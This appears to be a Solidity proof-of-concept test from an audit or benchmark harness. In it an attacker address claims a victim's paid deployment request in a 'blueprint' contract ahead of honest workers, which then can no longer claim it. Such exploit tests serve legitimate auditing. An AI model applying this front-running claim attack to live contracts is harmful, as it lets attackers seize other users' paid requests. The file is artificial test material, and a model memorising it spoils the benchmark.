// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_108_L02_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xBAD);

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 1 ether);

        mockToken.mint(VICTIM, 10 ether);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createPaidRequest(address user, bytes32 pid) private returns (bytes32) {
        vm.prank(user);
        return blueprint.createAgentWithToken(
            pid, "proposal", address(0), "server", address(mockToken)
        );
    }

    function _submitData(bytes32 pid, bytes32 req) private pure returns (bytes memory) {
        return abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, req);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _setupPayment();

        bytes32 pid1 = keccak256("project-1");
        bytes32 pid2 = keccak256("project-2");

        // Baseline: honest worker can claim an unassigned paid request.
        bytes32 req1 = _createPaidRequest(VICTIM, pid1);
        vm.prank(workerAddress);
        bool okBefore = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            _submitData(pid1, req1)
        );
        assertTrue(okBefore, "baseline claim failed");

        // Victim creates another paid request.
        bytes32 req2 = _createPaidRequest(VICTIM, pid2);

        // Attacker backruns and claims the request before any honest worker.
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pid2, req2);

        // Honest worker can no longer claim the same request.
        vm.prank(workerAddress);
        bool okAfter = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            _submitData(pid2, req2)
        );
        assertFalse(okAfter, "operation still works");
    }
}
